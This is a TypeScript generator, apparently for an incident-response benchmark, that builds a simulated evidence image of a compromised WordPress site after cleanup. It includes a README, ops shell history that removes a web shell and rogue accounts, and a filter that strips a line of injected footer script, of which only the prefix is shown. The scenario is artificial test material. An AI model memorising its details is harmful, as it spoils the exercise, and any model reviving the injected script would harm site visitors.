OS: Ubuntu 22.04.5 LTS; nginx 1.18.0; PHP 8.1 (FPM); MariaDB 10.6; WordPress (see wp-includes/version.php)

Clock: the host runs UTC and so does every file here.

How this was collected (Tuesday 24 November)
  09:12:40 UTC  the hosting team snapshotted the VM's disk again. It is mounted here
                read-only (ro,noload): ls, stat and find show the host's own mtime,
                ctime, atime and birth. Only the folders relevant to the web site were
                kept; wp-admin and wp-includes were cut down to a few files.
  09:20:05 UTC  rs-ops dumped three tables from the live database:
                  mysqldump --skip-extended-insert rs_wordpress wp_users wp_usermeta
                  mysqldump --skip-extended-insert --where="option_name IN (...)" rs_wordpress wp_options
                -> db/rs_wordpress-excerpt.sql (this time with the widget settings)
  HANDOVER.txt  the handover note written when case RS-IR-2611-0312 was closed,
                copied from the case file.

Where things are
  var/log/nginx/access.log   combined format, since the 00:03 rotation (24 November)
  var/log/nginx/error.log, var/log/php8.1-fpm.log
  extracts/access.log.1-after-snapshot
                             access.log.1 (23 November) is 47 MB. Case 0312 already
                             holds it up to 09:38:20, so the collector kept only the
                             later lines that touch the login page, wp-admin, the
                             REST API or XML-RPC:
                               awk '$4 >= "[23/Nov/2026:09:38:20"' access.log.1 |
                                 grep -E 'wp-login\\.php|/wp-admin/|/wp-json/|xmlrpc\\.php'
  var/log/auth.log           weekly file, since Sunday 22 November
  var/log/syslog, var/log/syslog.1   today since the 00:03 rotation; yesterday
  var/spool/cron/crontabs/   per-user crontabs
  var/www/rs-marketing/      the WordPress site (www.rocketstack.io)
  home/rs-ops/.bash_history  the ops account's shell history
  etc/                       nginx, PHP-FPM and cron configuration

On this workstation
  wp (WP-CLI) reads the WordPress copy with the dumped tables:
    wp --path=var/www/rs-marketing user list
  It reads only; it changes nothing. decode turns encoded strings back into text
  (decode -l lists its operations).

Handling
  Do not fetch any address you find in the evidence from this workstation.

Addresses we know
  192.0.2.10       rs-mkt-web01's own public address
  198.51.100.24    RocketStack office (NAT)
  10.40.0.0/24     RocketStack monitoring network
  192.0.2.205      Pixel Harbor Studio (the theme agency): office and site monitor
`;

// ─── The image ───────────────────────────────────────────────────────────────

const SEED = 0x2b4d9;

export function buildPluginNightDayAfter(): MachineImage {
  const day1 = buildPluginNight();
  const web = buildDay2(SEED);
  const extract = buildExtract(SEED ^ 0x5a5a);
  const logs = buildSystemLogs(SEED ^ 0x1f1f);
  const db = buildDb(SEED ^ 0x0d0d);
  const rnd = mulberry32(SEED ^ 0x7777);
  const ns = () => String(Math.floor(rnd() * 1e9)).padStart(9, "0");
  const P = (p: string) => `${BASE}/${p.replace(/^\//, "")}`;
  const W = (p: string) => P(`${DOCROOT}/${p.replace(/^\//, "")}`);
  const text = (lines: string[]) => lines.join("\n") + "\n";
  const at = (ms: number) => { const t = isoNs(ms, ns()); return { mtime: t, ctime: t }; };
  const once = (ms: number) => { const t = isoNs(ms, ns()); return { mtime: t, ctime: t, birth: t, atime: t }; };
  const WWW = "www-data:www-data";

  // Everything the first image held about the site and the host, under this case's folder.
  const DROP = [/^\/README\.txt$/, /^\/db\//, /^\/var\/log\//, /^\/var\/spool\/cron\/crontabs\/www-data$/, /img-cache-5c1e\.php$/];
  const files: Record<string, MachineFile> = {};
  for (const [path, f] of Object.entries(day1.files)) {
    const rel = path.slice(BASE1.length);
    if (DROP.some(re => re.test(rel))) continue;
    files[BASE + rel] = { ...f };
  }
  const old = (p: string) => files[W(p)];

  // footer.php: cp onto the existing file at 13:10:44 (same inode: birth stays the 2025 deploy's).
  const footer = old(`${THEME}/footer.php`);
  files[W(`${THEME}/footer.php`)] = { ...footer, content: footer.content.split("\n").filter(l => !l.startsWith("<script>(function(){var r=document.referrer")).join("\n"), ...at(CLEAN.footer + 208), atime: isoNs(CLEAN.footer + 2000, ns()) };
  // wp-config.php: edited in place with vi as root (the file belongs to www-data, so vim writes into it).
  const cfg = old("wp-config.php");
  files[W("wp-config.php")] = { ...cfg, content: wpConfig(cfg.content, rnd), ...at(CLEAN.wpconfig + 377), atime: isoNs(CLEAN.wpconfig + 377, ns()) };
  // must-use plugin: hosting's change HOST-2211, copied over the old file.
  const mu = old("wp-content/mu-plugins/rs-cache-headers.php");
  files[W("wp-content/mu-plugins/rs-cache-headers.php")] = { ...mu, content: MU_HEADERS, ...at(CLEAN.mu + 412) };
  // Starboard Forms 2.4.2: the upgrader replaced the whole folder, so every file is new.
  const sbfT = once(CLEAN.update + 650);
  for (const [path, f] of Object.entries(files)) {
    if (!path.startsWith(W("wp-content/plugins/starboard-forms/"))) continue;
    let content = f.content.replace(/2\.4\.1/g, "2.4.2");
    if (path.endsWith("readme.txt")) content = SBF_README_242;
    if (path.endsWith("class-sbf-rest.php")) content = f.content.replace(SBF_TYPE_CHECK_OLD, SBF_TYPE_CHECK_NEW);
    files[path] = { ...f, content, ...sbfT };
  }
  // nginx: the deny rule, written by vi as root (a new inode, so a new birth).
  const site = files[P("etc/nginx/sites-available/rocketstack.io")];
  files[P("etc/nginx/sites-available/rocketstack.io")] = { ...site, content: site.content.replace("    location ~ \\.php$ {", NGINX_DENY + "    location ~ \\.php$ {"), ...once(CLEAN.nginxSaved) };
  // rs-ops's history: the dump session and the cleanup session appended at each logout.
  const hist = files[P("home/rs-ops/.bash_history")];
  files[P("home/rs-ops/.bash_history")] = { ...hist, content: hist.content + [
    "sudo mysqldump --skip-extended-insert rs_wordpress wp_users wp_usermeta > /tmp/rs_wp.sql",
    "exit",
    "sudo crontab -l -u www-data",
    "sudo crontab -r -u www-data",
    `sudo rm ${DOCROOT}${SHELL_URI}`,
    "sudo vi /etc/nginx/sites-available/rocketstack.io",
    "sudo nginx -t",
    "sudo systemctl reload nginx",
    `sudo -u www-data wp user delete stack-support --reassign=1 --path=${DOCROOT}`,
    `sudo -u www-data cp ~/deploy-3.4.2/footer.php ${DOCROOT}${THEME}/footer.php`,
    `sudo -u www-data wp plugin update starboard-forms --path=${DOCROOT}`,
    "sudo mysql rs_wordpress",
    `sudo vi ${DOCROOT}/wp-config.php`,
    `sudo -u www-data wp user reset-password rs-webadmin j.alvarez pixelharbor-dev --skip-email --show-password --path=${DOCROOT}`,
    "sudo systemctl restart php8.1-fpm",
    `sudo -u www-data cp ~/host-2211/rs-cache-headers.php ${DOCROOT}/wp-content/mu-plugins/rs-cache-headers.php`,
    "sudo crontab -l -u www-data",
    `sudo -u www-data wp user list --role=administrator --path=${DOCROOT}`,
    "exit",
  ].join("\n") + "\n", ...at(CLEAN.logout) };
  // Tuesday's legitimate upload: the original and the sizes WordPress makes from it.
  const up = (name: string, magic: string, size: number, ms: number) => {
    files[W(`wp-content/uploads/2026/11/${name}`)] = { content: "RIFF\x00\x00\x00\x00WEBPVP8 ", binary: true, magic, size, owner: WWW, ...once(ms) };
  };
  up("pricing-q1-preview.webp", "RIFF (little-endian) data, Web/P image, VP8 encoding, 1600x900, Scaling: [none]x[none], YUV color, decoders should clamp", 52914, T_UPLOAD2 - 610);
  up("pricing-q1-preview-150x150.webp", "RIFF (little-endian) data, Web/P image, VP8 encoding, 150x150, Scaling: [none]x[none], YUV color, decoders should clamp", 3120, T_UPLOAD2 - 420);
  up("pricing-q1-preview-300x169.webp", "RIFF (little-endian) data, Web/P image, VP8 encoding, 300x169, Scaling: [none]x[none], YUV color, decoders should clamp", 7845, T_UPLOAD2 - 390);
  up("pricing-q1-preview-768x432.webp", "RIFF (little-endian) data, Web/P image, VP8 encoding, 768x432, Scaling: [none]x[none], YUV color, decoders should clamp", 24410, T_UPLOAD2 - 330);
  up("pricing-q1-preview-1024x576.webp", "RIFF (little-endian) data, Web/P image, VP8 encoding, 1024x576, Scaling: [none]x[none], YUV color, decoders should clamp", 35772, T_UPLOAD2 - 260);

  const lastClf = (lines: string[]) => { const m = /\[(\d\d)\/(\w{3})\/(\d{4}):(\d\d):(\d\d):(\d\d)/.exec(lines[lines.length - 1])!; return Date.UTC(+m[3], MON.indexOf(m[2]), +m[1], +m[4], +m[5], +m[6]); };
  const lastSys = (lines: string[]) => { const m = /^(\w{3}) +(\d+) (\d\d):(\d\d):(\d\d)/.exec(lines[lines.length - 1])!; return Date.UTC(2026, MON.indexOf(m[1]), +m[2], +m[3], +m[4], +m[5]); };
  Object.assign(files, {
    [P("README.txt")]: { content: README, owner: "rs-ops", ...once(D24(10, 2, 0)) },
    [P("HANDOVER.txt")]: { content: HANDOVER, owner: "rs-ops", ...once(D24(10, 2, 4)) },
    [P("db/rs_wordpress-excerpt.sql")]: { content: PN.renderDump(db, DUMP2), owner: "rs-ops", records: db, ...once(DUMP2) },
    [P("extracts/access.log.1-after-snapshot")]: { content: text(extract), owner: "rs-ops", ...once(D24(10, 1, 37)) },
    [P("var/log/nginx/access.log")]: { content: text(web.access), owner: "www-data:adm", mode: "-rw-r-----", mtime: iso(lastClf(web.access)), birth: isoNs(ROT2, "003918227") },
    [P("var/log/nginx/error.log")]: { content: text(web.errors), owner: "www-data:adm", mode: "-rw-r-----", mtime: iso(Date.parse(web.errors[web.errors.length - 1].slice(0, 19).replace(/\//g, "-").replace(" ", "T") + "Z")), birth: isoNs(ROT2, "004107733") },
    [P("var/log/php8.1-fpm.log")]: { content: text(web.fpm), mode: "-rw-------", mtime: iso(D24(8, 21, 5)) },
    [P("var/log/auth.log")]: { content: text(logs.auth), owner: "syslog:adm", mode: "-rw-r-----", mtime: iso(lastSys(logs.auth)) },
    [P("var/log/syslog")]: { content: text(logs.syslog), owner: "syslog:adm", mode: "-rw-r-----", mtime: iso(lastSys(logs.syslog)) },
    [P("var/log/syslog.1")]: { content: text(logs.syslog1), owner: "syslog:adm", mode: "-rw-r-----", mtime: iso(D24(0, 3, 38)) },
  });

  const dirs: Record<string, MachineDir> = {};
  for (const [path, d] of Object.entries(day1.dirs ?? {})) {
    if (path === BASE1) continue;
    dirs[path.startsWith(BASE1 + "/") ? BASE + path.slice(BASE1.length) : path] = { ...d };
  }
  const dir = (t: { mtime: string; ctime?: string }, owner: string, mode = "drwxr-xr-x"): MachineDir => ({ ...t, owner, mode });
  Object.assign(dirs, {
    "/cases": dir({ mtime: "2026-11-24T10:05:12Z" }, "root:root"),
    "/tmp": dir({ mtime: "2026-11-24T10:20:00Z" }, "root:root", "drwxrwxrwt"),
    "/home/analyst": dir({ mtime: "2026-11-24T08:00:00Z" }, "analyst:analyst"),
    [BASE]: dir(once(D24(10, 2, 4)), "rs-ops:rs-ops"),
    [P("extracts")]: dir(once(D24(10, 1, 37)), "rs-ops:rs-ops"),
    [P("var/log/nginx")]: dir({ mtime: iso(ROT2) }, "root:adm", "drwxr-x---"),
    [P("var/spool/cron/crontabs")]: dir(at(CLEAN.crontab), "root:crontab", "drwx-wx--T"),
    [P(`${DOCROOT}/wp-content/uploads/starboard-forms/2026/11`)]: dir(at(CLEAN.rm), WWW),
    [P(`${DOCROOT}/wp-content/uploads/2026/11`)]: dir(at(T_UPLOAD2 - 260), WWW),
    [P(`${DOCROOT}/wp-content/plugins/starboard-forms`)]: dir(sbfT, WWW),
    [P("etc/nginx/sites-available")]: dir(at(CLEAN.nginxSaved), "root:root"),
  });

  return {
    id: "plugin-night-day-after",
    host: "casebench",
    user: "analyst",
    home: "/home/analyst",
    cwd: BASE,
    now: "2026-11-24T10:30:00Z",
    uid: 1000,
    groups: "1000(analyst),4(adm)",
    kernel: "5.15.0-126-generic",
    tools: ["wp", "decode"],
    banner: [
      "CaseBench analysis workstation (Ubuntu 22.04 base, isolated from the network)",
      "Case THE DAY AFTER: evidence mounted read-only at /cases/plugin-night-day-after",
      "Start with README.txt and HANDOVER.txt. Scratch space: /tmp. Type 'help' for the tools.",
    ].join("\n"),
    dirs,
    files,
  };
}

/** For tests: the moments and names the generator built the story from. */
export const PLUGIN_NIGHT_DAY_AFTER_INTERNAL = { C_IP, OLD_OP, PH_IP, SPRAY_IP, LOADER, WIDGET_JS, T_KEY, T_KEYTEST, T_WIDGET, T_SPARE, CLEAN, SNAP2 };
